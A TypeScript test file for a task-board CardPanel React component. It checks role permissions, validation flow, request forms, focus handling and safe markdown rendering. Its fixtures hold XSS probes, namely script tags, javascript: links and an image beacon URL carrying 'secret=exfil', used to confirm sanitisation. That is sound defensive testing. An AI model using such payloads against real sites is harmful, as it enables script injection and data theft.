import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { Actor, CardDetail, Request, WhyResponse } from '../api/types';
import { setStoredToken } from '../shell/browser';
import { CardPanel } from './CardPanel';

const approvedDetail: CardDetail = {
  id: 10,
  project_id: 1,
  parent_id: null,
  title: 'Approved card',
  description:
    '**Ready** <script>alert(1)</script> [bad](javascript:alert(1)) ![suivi](http://127.0.0.1:9999/pixel.png?secret=exfil) ![badimg](javascript:alert(1))',
  status: 'review',
  position: 1024,
  priority: 'medium',
  assignee: 'worker',
  reviewer: 'qc',
  review_state: 'approved',
  reviewed_by: 'qc-1',
  reviewed_harness: 'claude-code',
  approved_sha: 'deadbeef',
  validated_by: null,
  validated_at: null,
  validated_sha: null,
  delegated: false,
  returned_cause: null,
  frozen: null,
  proposal: null,
  entry_seq: 1,
  entered_at: 1_700_000_000_000,
  rework_rounds: 0,
  merged_sha: null,
  merged_at: null,
  created_by: 'user',
  created_at: 1_700_000_000_000,
  updated_at: 1_700_000_000_000,
  archived_at: null,
  running: null,
  comment_count: 0,
  sub_cards: [],
};

const whyResponse: WhyResponse = {
  why: { code: 'awaiting_validation', approved_by: 'qc-1', delegation: true },
  sentence: 'approved by qc-1: awaiting validation',
};

function stubApiFetch() {
  vi.stubGlobal(
    'fetch',
    vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith('/api/cards/10')) {
        return new Response(JSON.stringify(approvedDetail), { status: 200 });
      }
      if (url.endsWith('/api/cards/10/why')) {
        return new Response(JSON.stringify(whyResponse), { status: 200 });
      }
      return new Response(JSON.stringify([]), { status: 200 });
    }),
  );
}

function renderPanel(actor: Actor, onClose: () => void = () => {}) {
  const qc = new QueryClient({
    defaultOptions: { queries: { retry: false } },
  });
  return render(
    <QueryClientProvider client={qc}>
      <CardPanel
        cardId={10}
        actor={actor}
        roles={[]}
        onClose={onClose}
        onSelectCard={() => {}}
        onError={() => {}}
      />
    </QueryClientProvider>,
  );
}

describe('CardPanel, a pull request', () => {
  afterEach(() => {
    cleanup();
    vi.unstubAllGlobals();
  });

  const panelOf = async (pull_request: string | null) => {
    setStoredToken('test-token');
    vi.stubGlobal(
      'fetch',
      vi.fn(async (input: RequestInfo | URL) => {
        const url = String(input);
        if (url.endsWith('/api/cards/10')) {
          return new Response(JSON.stringify({ ...approvedDetail, status: 'done', pull_request }));
        }
        if (url.endsWith('/api/cards/10/why')) return new Response(JSON.stringify(whyResponse));
        return new Response('[]');
      }),
    );
    renderPanel({ type: 'human' });
    await screen.findByRole('heading', { name: 'Approved card' });
    return document.querySelector('[data-field="pull-request"]');
  };

  it('t02_the_panel_links_the_pull_request_and_says_nothing_without_one', async () => {
    const url = 'https://forge.invalid/owner/repo/pull/12';
    const line = await panelOf(url);
    const link = line?.querySelector('a');
    expect(link?.getAttribute('href')).toBe(url);
    expect(link?.getAttribute('target')).toBe('_blank');
    cleanup();
    expect(await panelOf(null)).toBeNull();
    cleanup();
    const odd = await panelOf('javascript:alert(1)');
    expect(odd?.querySelector('a')).toBeNull();
  });
});

describe('CardPanel permissions and markdown', () => {
  beforeEach(() => {
    setStoredToken('test-token');
    stubApiFetch();
  });

  afterEach(() => {
    cleanup();
    vi.unstubAllGlobals();
  });

  it('t02_card_panel_shows_validate_to_user_and_not_to_agent', async () => {
    renderPanel({ type: 'human' });
    const validateBtn = await screen.findByRole('button', { name: 'Validate' });
    expect(validateBtn).toBeTruthy();

    // Verify Markdown renders safely without raw <script> tag, javascript: link, or <img> tag.
    expect(document.querySelector('script')).toBeNull();
    expect(document.querySelector('img')).toBeNull();
    const strong = screen.getByText('Ready');
    expect(strong.tagName.toLowerCase()).toBe('strong');
    const badLink = screen.getByText('bad') as HTMLAnchorElement;
    expect(badLink.getAttribute('href') ?? '').toBe('');
    const imgAsLink = screen.getByText('suivi') as HTMLAnchorElement;
    expect(imgAsLink.tagName.toLowerCase()).toBe('a');
    expect(imgAsLink.getAttribute('href')).toBe('http://127.0.0.1:9999/pixel.png?secret=exfil');

    cleanup();

    const agentActor: Actor = {
      type: 'agent',
      role: 'worker',
      instance: 1,
      run: 3,
      card: 10,
      kind: 'work',
      harness: 'claude-code',
    };
    renderPanel(agentActor);
    await screen.findByRole('heading', { name: 'Approved card' });
    expect(screen.queryByRole('button', { name: 'Validate' })).toBeNull();
  });

  it('t02b_ask_request_decision_collects_options', async () => {
    const fetchMock = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (url.endsWith('/api/cards/10')) {
        return new Response(JSON.stringify(approvedDetail), { status: 200 });
      }
      if (url.endsWith('/api/cards/10/why')) {
        return new Response(JSON.stringify(whyResponse), { status: 200 });
      }
      if (url.endsWith('/api/cards/10/requests') && init?.method === 'POST') {
        return new Response(
          JSON.stringify({
            id: 50,
            card_id: 10,
            run_id: null,
            kind: 'decision',
            text: 'Pick one',
            form: {},
            asked_by: 'user',
            asked_at: 1_700_000_000_000,
            answered_by: null,
            answered_at: null,
            answer: null,
            withdrawn_at: null,
          }),
          { status: 201 },
        );
      }
      return new Response(JSON.stringify([]), { status: 200 });
    });
    vi.stubGlobal('fetch', fetchMock);

    renderPanel({ type: 'human' });
    fireEvent.click(await screen.findByRole('button', { name: 'Ask request' }));
    fireEvent.change(screen.getByPlaceholderText('What do you need from the user?'), {
      target: { value: 'Pick one' },
    });
    fireEvent.change(screen.getByPlaceholderText('Option 1'), {
      target: { value: 'Opt A' },
    });
    fireEvent.change(screen.getByPlaceholderText('Option 2'), {
      target: { value: 'Opt B' },
    });
    fireEvent.click(screen.getByRole('button', { name: 'Send request' }));

    await waitFor(() => {
      const post = fetchMock.mock.calls.find(
        ([u, i]) => String(u).endsWith('/api/cards/10/requests') && i?.method === 'POST',
      );
      expect(post).toBeTruthy();
      const body = JSON.parse(String(post?.[1]?.body));
      expect(body.kind).toBe('decision');
      expect(body.form.options.map((o: { label: string }) => o.label)).toEqual(['Opt A', 'Opt B']);
      expect(body.form.options.map((o: { id: string }) => o.id)).toEqual(['o1', 'o2']);
      // A decision recommends exactly one option and says why.
      expect(body.form.options.filter((o: { recommended: boolean }) => o.recommended)).toHaveLength(
        1,
      );
      expect(body.form.why).toBe('Pick one');
      expect(body.options).toBeUndefined();
    });
  });
});

function openRequest(overrides: Partial<Request>): Request {
  return {
    id: 7,
    card_id: 10,
    kind: 'decision',
    text: 'Which width?',
    form: {},
    asked_by: 'worker-1',
    run_id: 3,
    asked_at: 1_700_000_000_000,
    answer: null,
    answered_by: null,
    answered_at: null,
    withdrawn_at: null,
    applied_by: null,
    applied_at: null,
    applied_note: null,
    ...overrides,
  };
}

describe('CardPanel requests', () => {
  afterEach(() => {
    cleanup();
    vi.unstubAllGlobals();
  });

  const answers: string[] = [];

  function stubRequests(requests: Request[]) {
    answers.length = 0;
    const fetchMock = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (url.endsWith('/api/cards/10')) {
        return new Response(JSON.stringify(approvedDetail), { status: 200 });
      }
      if (url.endsWith('/api/cards/10/why')) {
        return new Response(JSON.stringify(whyResponse), { status: 200 });
      }
      if (url.endsWith('/api/cards/10/requests')) {
        return new Response(JSON.stringify(requests), { status: 200 });
      }
      if (url.endsWith('/api/requests/7/answer')) {
        answers.push(String(init?.body));
        return new Response(JSON.stringify(openRequest({})), { status: 200 });
      }
      return new Response(JSON.stringify([]), { status: 200 });
    });
    vi.stubGlobal('fetch', fetchMock);
  }

  it('t21_the_list_reads_the_options_of_the_form_and_answers_with_the_choice', async () => {
    setStoredToken('test-token');
    stubRequests([
      openRequest({
        form: {
          options: [
            {
              id: 'keep',
              label: 'Keep 11 mm',
              implies: '',
              pros: [],
              cons: [],
              recommended: false,
            },
            {
              id: 'wider',
              label: 'Go to 12 mm',
              implies: '',
              pros: [],
              cons: [],
              recommended: true,
            },
          ],
        },
      }),
    ]);
    renderPanel({ type: 'human' });
    fireEvent.click(await screen.findByLabelText(/Go to 12 mm/));
    fireEvent.click(screen.getByRole('button', { name: 'Submit answer' }));
    await waitFor(() => expect(answers).toHaveLength(1));
    expect(JSON.parse(answers[0] ?? '')).toEqual({ choice: 'wider' });
  });

  it('t21_a_request_with_fields_shows_the_link_and_no_form', async () => {
    setStoredToken('test-token');
    stubRequests([
      openRequest({
        kind: 'validation',
        form: {
          fields: [
            {
              id: 'by_when',
              label: 'Needed by',
              kind: { type: 'text' },
              required: false,
            },
          ],
        },
      }),
    ]);
    renderPanel({ type: 'human' });
    const link = await screen.findByRole('link', { name: 'Open the page' });
    expect(link.getAttribute('href')).toBe('/requests/7');
    expect(screen.queryByRole('button', { name: 'Submit answer' })).toBeNull();
    expect(screen.queryByRole('radio')).toBeNull();
  });
});

describe('CardPanel: the lead validates what the reason says it may', () => {
  const lead: Actor = { type: 'lead' };
  const user: Actor = { type: 'human' };
  const refused: WhyResponse = {
    // The setting is on, but this card is not the lead's to validate.
    why: { code: 'awaiting_validation', approved_by: 'qc-1', delegation: false },
    sentence: 'approved by qc-1: the user validates it',
  };
  const frozen: WhyResponse = {
    why: { code: 'frozen', by: 'user', reason: 'waits', until_cards: [], until_request: null },
    sentence: 'frozen: waits',
  };

  beforeEach(() => setStoredToken('test-token'));
  afterEach(() => {
    cleanup();
    vi.unstubAllGlobals();
  });

  async function drawn(actor: Actor, reason: WhyResponse) {
    vi.stubGlobal(
      'fetch',
      vi.fn(async (input: RequestInfo | URL) => {
        const url = String(input);
        if (url.endsWith('/api/cards/10')) {
          return new Response(JSON.stringify(approvedDetail), { status: 200 });
        }
        if (url.endsWith('/api/cards/10/why')) {
          return new Response(JSON.stringify(reason), { status: 200 });
        }
        return new Response(JSON.stringify([]), { status: 200 });
      }),
    );
    renderPanel(actor);
    // The reason is drawn: the panel decides on it, not on the card's own fields.
    await waitFor(() =>
      expect(document.querySelector(`[data-why-code="${reason.why.code}"]`)).not.toBeNull(),
    );
    return {
      validate: screen.queryByRole('button', { name: 'Validate' }),
      done: document.querySelector('select option[value="done"]'),
    };
  }

  it('t23_the_lead_is_offered_validation_only_when_the_reason_says_it_may', async () => {
    const no = await drawn(lead, refused);
    expect(no.validate).toBeNull();
    expect(no.done).toBeNull();
    cleanup();

    const yes = await drawn(lead, whyResponse);
    expect(yes.validate).not.toBeNull();
    expect(yes.done).not.toBeNull();
    cleanup();

    const held = await drawn(lead, frozen);
    expect(held.validate).toBeNull();
    expect(held.done).toBeNull();
  });

  it('t23_the_user_sees_the_button_whatever_the_reason', async () => {
    for (const reason of [refused, whyResponse, frozen]) {
      const seen = await drawn(user, reason);
      expect(seen.validate, reason.why.code).not.toBeNull();
      expect(seen.done, reason.why.code).not.toBeNull();
      cleanup();
    }
  });

  it('t23_the_lead_sees_no_button_while_the_reason_loads', async () => {
    vi.stubGlobal(
      'fetch',
      vi.fn(async (input: RequestInfo | URL) => {
        const url = String(input);
        if (url.endsWith('/api/cards/10')) {
          return new Response(JSON.stringify(approvedDetail), { status: 200 });
        }
        if (url.endsWith('/api/cards/10/why')) return new Promise<Response>(() => {});
        return new Response(JSON.stringify([]), { status: 200 });
      }),
    );
    renderPanel(lead);
    await screen.findByRole('heading', { name: 'Approved card' });
    expect(screen.queryByRole('button', { name: 'Validate' })).toBeNull();
    expect(document.querySelector('select option[value="done"]')).toBeNull();
  });
});

describe('CardPanel: Valider steps forward only for an approved card', () => {
  const user: Actor = { type: 'human' };

  beforeEach(() => setStoredToken('test-token'));
  afterEach(() => {
    cleanup();
    vi.unstubAllGlobals();
  });

  function stubFor(status: CardDetail['status'], reason: WhyResponse) {
    const moveBodies: unknown[] = [];
    const fetchMock = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (url.endsWith('/move') && init) {
        moveBodies.push(JSON.parse(String(init.body)));
      }
      if (url.endsWith('/api/cards/10')) {
        return new Response(JSON.stringify({ ...approvedDetail, status, review_state: null }), {
          status: 200,
        });
      }
      if (url.endsWith('/api/cards/10/why')) {
        return new Response(JSON.stringify(reason), { status: 200 });
      }
      return new Response(JSON.stringify([]), { status: 200 });
    });
    vi.stubGlobal('fetch', fetchMock);
    return { fetchMock, moveBodies };
  }

  const held: WhyResponse = {
    why: { code: 'already_ran', cause: 'by_human', run: 11 },
    sentence: 'had its run: relaunch it',
  };

  async function drawn(status: CardDetail['status'], reason: WhyResponse) {
    const recorded = stubFor(status, reason);
    renderPanel(user);
    await waitFor(() =>
      expect(document.querySelector(`[data-why-code="${reason.why.code}"]`)).not.toBeNull(),
    );
    return recorded;
  }

  it('puts the button first and green only once the reason says the card is approved', async () => {
    await drawn('in_progress', held);
    expect(document.querySelector('[data-validate="second"]')).not.toBeNull();
    // Second in rank, and still a button one can press: the muted ink of its neighbour read as disabled.
    expect(document.querySelector<HTMLElement>('[data-validate="second"]')?.style.color).toBe('var(--wz-text)');
    expect(document.querySelector('[data-validate="first"]')).toBeNull();
    cleanup();

    await drawn('review', whyResponse);
    expect(document.querySelector('[data-validate="first"]')).not.toBeNull();
    expect(document.querySelector('[data-validate="second"]')).toBeNull();
  });

  it('asks before validating a card that is not approved, saying what is missing', async () => {
    const said: [CardDetail['status'], WhyResponse, RegExp][] = [
      ['backlog', held, /has not started/],
      ['in_progress', held, /still being worked on/],
      ['review', held, /no reviewer has approved/],
    ];
    for (const [status, reason, missing] of said) {
      const { fetchMock } = await drawn(status, reason);
      fireEvent.click(document.querySelector('[data-validate="second"]') as HTMLElement);
      const confirm = document.querySelector('[data-panel-validate="confirm"]');
      expect(confirm, status).not.toBeNull();
      expect(confirm?.textContent ?? '', status).toMatch(missing);
      expect(fetchMock.mock.calls.some(([url]) => String(url).endsWith('/move'))).toBe(false);
      cleanup();
    }
  });

  it('moves the card only once the asking is confirmed, and cancel moves nothing', async () => {
    const { fetchMock } = await drawn('in_progress', held);
    fireEvent.click(document.querySelector('[data-validate="second"]') as HTMLElement);
    fireEvent.click(screen.getByRole('button', { name: 'Cancel' }));
    expect(fetchMock.mock.calls.some(([url]) => String(url).endsWith('/move'))).toBe(false);
    expect(document.querySelector('[data-panel-validate="confirm"]')).toBeNull();
    cleanup();

    const { fetchMock: again, moveBodies } = await drawn('in_progress', held);
    fireEvent.click(document.querySelector('[data-validate="second"]') as HTMLElement);
    fireEvent.click(screen.getByRole('button', { name: 'Validate anyway' }));
    await waitFor(() =>
      expect(again.mock.calls.some(([url]) => String(url).endsWith('/move'))).toBe(true),
    );
    expect(moveBodies).toEqual([{ to: 'done' }]);
  });

  it('validates an approved card in one click, with no asking', async () => {
    const { fetchMock } = await drawn('review', whyResponse);
    fireEvent.click(document.querySelector('[data-validate="first"]') as HTMLElement);
    await waitFor(() =>
      expect(fetchMock.mock.calls.some(([url]) => String(url).endsWith('/move'))).toBe(true),
    );
    expect(document.querySelector('[data-panel-validate="confirm"]')).toBeNull();
  });
});

describe('CardPanel gestures', () => {
  beforeEach(() => {
    setStoredToken('test-token');
    stubApiFetch();
  });

  afterEach(() => {
    cleanup();
    vi.unstubAllGlobals();
  });

  it('t01_only_the_lead_is_offered_to_ask_a_gesture', async () => {
    renderPanel({ type: 'human' });
    await screen.findByRole('heading', { name: 'Approved card' });
    expect(screen.queryByRole('button', { name: 'Ask the user a gesture' })).toBeNull();
    cleanup();
    renderPanel({ type: 'lead' });
    fireEvent.click(await screen.findByRole('button', { name: 'Ask the user a gesture' }));
    expect(screen.getByRole('dialog', { name: 'Ask the user a gesture' })).toBeTruthy();
  });

  it('t01_a_gestures_panel_links_to_the_asking_card', async () => {
    const opened: number[] = [];
    vi.stubGlobal(
      'fetch',
      vi.fn(async (input: RequestInfo | URL) => {
        const url = String(input);
        if (url.endsWith('/api/cards/10')) {
          return new Response(JSON.stringify({ ...approvedDetail, gesture_for: 4 }), { status: 200 });
        }
        if (url.endsWith('/api/cards/10/why')) {
          return new Response(JSON.stringify(whyResponse), { status: 200 });
        }
        return new Response(JSON.stringify([]), { status: 200 });
      }),
    );
    const qc = new QueryClient({ defaultOptions: { queries: { retry: false } } });
    render(
      <QueryClientProvider client={qc}>
        <CardPanel
          cardId={10}
          actor={{ type: 'human' }}
          roles={[]}
          onClose={() => {}}
          onSelectCard={(id) => opened.push(id)}
          onError={() => {}}
        />
      </QueryClientProvider>,
    );
    fireEvent.click(await screen.findByRole('button', { name: 'Asked from card #4' }));
    expect(opened).toEqual([4]);
  });

  describe('repository line', () => {
    const project = {
      id: 1,
      slug: 'alpha',
      name: 'Alpha',
      repo: '/repos/alpha-web',
      main_branch: 'main',
      verify_cmd: null,
      created_at: 1_700_000_000_000,
      archived_at: null,
      description: '',
      status: 'active',
      spec_version: 0,
      builds_on: [],
      used_by: [],
    };
    let repos: unknown[];
    let runs: unknown[];
    let card: CardDetail;
    let patches: unknown[];

    beforeEach(() => {
      repos = [{ name: 'api', path: '/repos/api', main_branch: 'main', verify_cmd: null }];
      runs = [];
      card = { ...approvedDetail, status: 'todo', review_state: null, repo: 'api' };
      patches = [];
      vi.stubGlobal(
        'fetch',
        vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
          const path = new URL(String(input)).pathname;
          const json = (body: unknown) => new Response(JSON.stringify(body), { status: 200 });
          if (path === '/api/cards/10' && init?.method === 'PATCH') {
            const patch = JSON.parse(String(init.body));
            patches.push(patch);
            card = { ...card, repo: patch.repo === '' ? null : patch.repo };
            return json(card);
          }
          if (path === '/api/cards/10') return json(card);
          if (path === '/api/cards/10/why') return json(whyResponse);
          if (path === '/api/cards/10/runs') return json(runs);
          if (path === '/api/projects') return json([project]);
          if (path === '/api/projects/alpha/repos') return json(repos);
          return json([]);
        }),
      );
    });

    it('t05_the_user_and_the_lead_choose_while_the_card_has_no_run_and_the_own_sends_empty', async () => {
      renderPanel({ type: 'human' });
      const select = (await screen.findByLabelText('Repository')) as HTMLSelectElement;
      expect(select.tagName).toBe('SELECT');
      expect(select.value).toBe('api');
      expect([...select.options].map((o) => o.textContent)).toEqual(['alpha-web', 'api']);
      fireEvent.change(select, { target: { value: '' } });
      await waitFor(() => expect(patches).toEqual([{ repo: '' }]));
      fireEvent.change(select, { target: { value: 'api' } });
      await waitFor(() => expect(patches).toEqual([{ repo: '' }, { repo: 'api' }]));
      cleanup();
      renderPanel({ type: 'lead' });
      expect((await screen.findByLabelText('Repository')).tagName).toBe('SELECT');
    });

    it('t05_a_card_that_has_run_shows_a_text', async () => {
      runs = [{ id: 1, card_id: 10, kind: 'work', role: 'worker', instance: 1, harness: 'claude-code', started_at: 1, ended_at: null, outcome: null, cause: null, note: null, sandboxed: true, trial: false, entry_seq: 1, usage: { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0, cost_usd: null } }];
      renderPanel({ type: 'human' });
      await waitFor(() => expect(document.querySelector('[data-field="repo"]')).not.toBeNull());
      await waitFor(() => expect(document.querySelector('select#card-panel-repo')).toBeNull());
      expect(document.querySelector('#card-panel-repo')?.textContent).toBe('api');
    });

    it('t05_an_agents_token_sees_a_text_and_the_line_needs_more_than_one_repository', async () => {
      renderPanel({ type: 'agent', role: 'worker', instance: 1, run: 3, card: 10, kind: 'work', harness: 'claude-code' });
      await waitFor(() => expect(document.querySelector('#card-panel-repo')).not.toBeNull());
      expect(document.querySelector('select#card-panel-repo')).toBeNull();
      cleanup();
      repos = [];
      renderPanel({ type: 'human' });
      await screen.findByRole('heading', { name: 'Approved card' });
      await new Promise((resolve) => setTimeout(resolve, 20));
      expect(document.querySelector('[data-field="repo"]')).toBeNull();
    });
  });
});

describe('CardPanel, what is read before a decision', () => {
  afterEach(() => {
    cleanup();
    vi.unstubAllGlobals();
  });

  const comment = {
    id: 1,
    card_id: 10,
    author: 'worker-1',
    body: 'Fixed `cart.py`.\nThe **tests** pass. <script>alert(1)</script>',
    created_at: 1_700_000_000_000,
  };

  it('t04_a_comment_is_drawn_as_markdown_and_its_html_is_text', async () => {
    setStoredToken('test-token');
    const changes = {
      state: 'branch',
      base: 'a',
      head: 'b',
      commits: [{ sha: 'c0ffee1', subject: 'Total the cart', author: 'worker-1', at: 1_700_000_000_000 }],
      commit_count: 1,
      files: [{ path: 'cart.py', from: null, kind: 'modified', added: 2, removed: 1 }],
      file_count: 1,
      added: 2,
      removed: 1,
    };
    vi.stubGlobal(
      'fetch',
      vi.fn(async (input: RequestInfo | URL) => {
        const url = String(input);
        if (url.endsWith('/api/cards/10')) return new Response(JSON.stringify(approvedDetail));
        if (url.endsWith('/api/cards/10/why')) return new Response(JSON.stringify(whyResponse));
        if (url.endsWith('/api/cards/10/comments')) return new Response(JSON.stringify([comment]));
        if (url.endsWith('/api/cards/10/changes')) return new Response(JSON.stringify(changes));
        return new Response('[]');
      }),
    );
    renderPanel({ type: 'human' });

    expect((await screen.findByText('tests')).tagName).toBe('STRONG');
    const code = [...document.querySelectorAll('code')].map((el) => el.textContent);
    expect(code).toEqual(['cart.py']);
    expect(document.querySelector('script')).toBeNull();
    expect(document.body.textContent).toContain('<script>alert(1)</script>');
    expect(document.body.textContent).not.toContain('`');

    // What changes is read above the button that validates it.
    const section = await waitFor(() => {
      const found = document.querySelector('[data-block="changes"]');
      expect(found).not.toBeNull();
      return found as Element;
    });
    const validate = screen.getByRole('button', { name: 'Validate' });
    expect(section.compareDocumentPosition(validate) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
  });
});

describe('CardPanel keyboard', () => {
  beforeEach(() => {
    setStoredToken('test-token');
    stubApiFetch();
  });

  afterEach(() => {
    cleanup();
    vi.unstubAllGlobals();
  });

  it('t05_the_focus_lands_in_the_panel_and_escape_closes_it', async () => {
    const onClose = vi.fn();
    const opener = document.createElement('button');
    document.body.append(opener);
    opener.focus();
    renderPanel({ type: 'human' }, onClose);
    await screen.findByRole('heading', { name: 'Approved card' });
    const panel = screen.getByRole('dialog');
    expect(document.activeElement).toBe(panel);
    fireEvent.keyDown(panel, { key: 'Escape' });
    expect(onClose).toHaveBeenCalledTimes(1);
    opener.remove();
  });

  it('t05_escape_closes_the_gesture_dialog_alone_and_gives_the_focus_back', async () => {
    const onClose = vi.fn();
    renderPanel({ type: 'lead' }, onClose);
    const ask = await screen.findByRole('button', { name: 'Ask the user a gesture' });
    ask.focus();
    fireEvent.click(ask);
    const title = await screen.findByLabelText('What the user does');
    expect(document.activeElement).toBe(title);
    fireEvent.keyDown(title, { key: 'Escape' });
    expect(onClose).not.toHaveBeenCalled();
    expect(screen.queryByLabelText('What the user does')).toBeNull();
    expect(document.activeElement).toBe(ask);
    fireEvent.keyDown(ask, { key: 'Escape' });
    expect(onClose).toHaveBeenCalledTimes(1);
  });
});

describe('CardPanel: what the panel says of a card that came back, and of a frozen one', () => {
  const user: Actor = { type: 'human' };

  beforeEach(() => setStoredToken('test-token'));
  afterEach(() => {
    cleanup();
    vi.unstubAllGlobals();
  });

  function stub(card: Partial<CardDetail>, why: WhyResponse, requests: Request[] = []) {
    vi.stubGlobal(
      'fetch',
      vi.fn(async (input: RequestInfo | URL) => {
        const url = String(input);
        if (url.endsWith('/api/cards/10')) {
          return new Response(JSON.stringify({ ...approvedDetail, review_state: null, ...card }));
        }
        if (url.endsWith('/api/cards/10/why')) return new Response(JSON.stringify(why));
        if (url.includes('/requests')) return new Response(JSON.stringify(requests));
        return new Response('[]');
      }),
    );
    renderPanel(user);
  }

  const held: WhyResponse = {
    why: { code: 'already_ran', cause: 'by_human', run: 11 },
    sentence: 'had its run: relaunch it',
  };

  const askToValidate = async () => {
    await waitFor(() => expect(document.querySelector('[data-validate="second"]')).not.toBeNull());
    fireEvent.click(document.querySelector('[data-validate="second"]') as HTMLElement);
    return document.querySelector('[data-panel-validate="confirm"]')?.textContent ?? '';
  };

  it('says a returned card was validated, then why it came back', async () => {
    stub({ status: 'in_progress', returned_cause: 'verify_failed' }, held);
    const said = await askToValidate();
    expect(said).toMatch(/was validated, then returned: the project's check failed/);
    expect(said).not.toContain('nothing has been reviewed');
  });

  it('says a card sent back by its reviewer was read', async () => {
    stub({ status: 'in_progress', review_state: 'changes_requested' }, held);
    const said = await askToValidate();
    expect(said).toMatch(/was reviewed and changes were asked/);
    expect(said).not.toContain('nothing has been reviewed');
  });

  const question = 'What should happen to the card now?';
  const request = {
    id: 2,
    card_id: 10,
    kind: 'validation',
    text: question,
    form: {},
    asked_by: 'worker-1',
    asked_at: 1_700_000_000_000,
    run_id: null,
    answer: null,
    answered_at: null,
    applied_at: null,
    applied_by: null,
    withdrawn_at: null,
  } as unknown as Request;

  it('says the reason of a freeze once, with the request right under it', async () => {
    const frozen = { by: 'worker-1', since: 1_700_000_000_000, reason: question, until_cards: [], until_request: 2 };
    stub(
      { status: 'in_progress', frozen },
      {
        why: { code: 'frozen', by: 'worker-1', reason: question, until_cards: [], until_request: 2 },
        sentence: 'x',
      },
      [request],
    );
    await screen.findByRole('link', { name: question });
    const panel = screen.getByRole('dialog');
    expect(panel.textContent?.split(question)).toHaveLength(2);
    const banner = panel.querySelector('[data-panel-frozen="true"]') as HTMLElement;
    expect(banner.getAttribute('data-why-code')).toBe('frozen');
    expect(banner.textContent).toContain('request #2');
    expect(banner.nextElementSibling?.querySelector('[data-request-id="2"]')).not.toBeNull();
  });

  it('keeps the reason of a freeze that no request explains', async () => {
    const frozen = { by: 'user', since: 1_700_000_000_000, reason: 'Waiting on spec', until_cards: [4], until_request: null };
    stub(
      { status: 'in_progress', frozen },
      {
        why: { code: 'frozen', by: 'user', reason: 'Waiting on spec', until_cards: [4], until_request: null },
        sentence: 'x',
      },
    );
    await waitFor(() => expect(document.querySelector('[data-panel-frozen="true"]')).not.toBeNull());
    await waitFor(() =>
      expect(document.querySelector('[data-why-code="frozen"]')?.textContent).toContain('Waiting on spec'),
    );
    expect(screen.getByRole('dialog').textContent?.split('Waiting on spec')).toHaveLength(2);
    expect(screen.getByRole('button', { name: 'Thaw' })).toBeTruthy();
  });
});

describe('CardPanel, closed', () => {
  afterEach(() => {
    cleanup();
    vi.unstubAllGlobals();
    document.body.innerHTML = '';
  });

  // WebKit, the desktop window's engine, does not focus a button that is clicked.
  it('gives_the_focus_to_the_tile_of_its_card_when_nothing_had_it', async () => {
    setStoredToken('test-token');
    stubApiFetch();
    const tile = document.createElement('div');
    tile.dataset.cardId = '10';
    const open = document.createElement('button');
    tile.append(open);
    document.body.append(tile);
    const view = renderPanel({ type: 'human' });
    await screen.findByRole('heading', { name: 'Approved card' });
    view.unmount();
    expect(document.activeElement).toBe(open);
  });
});
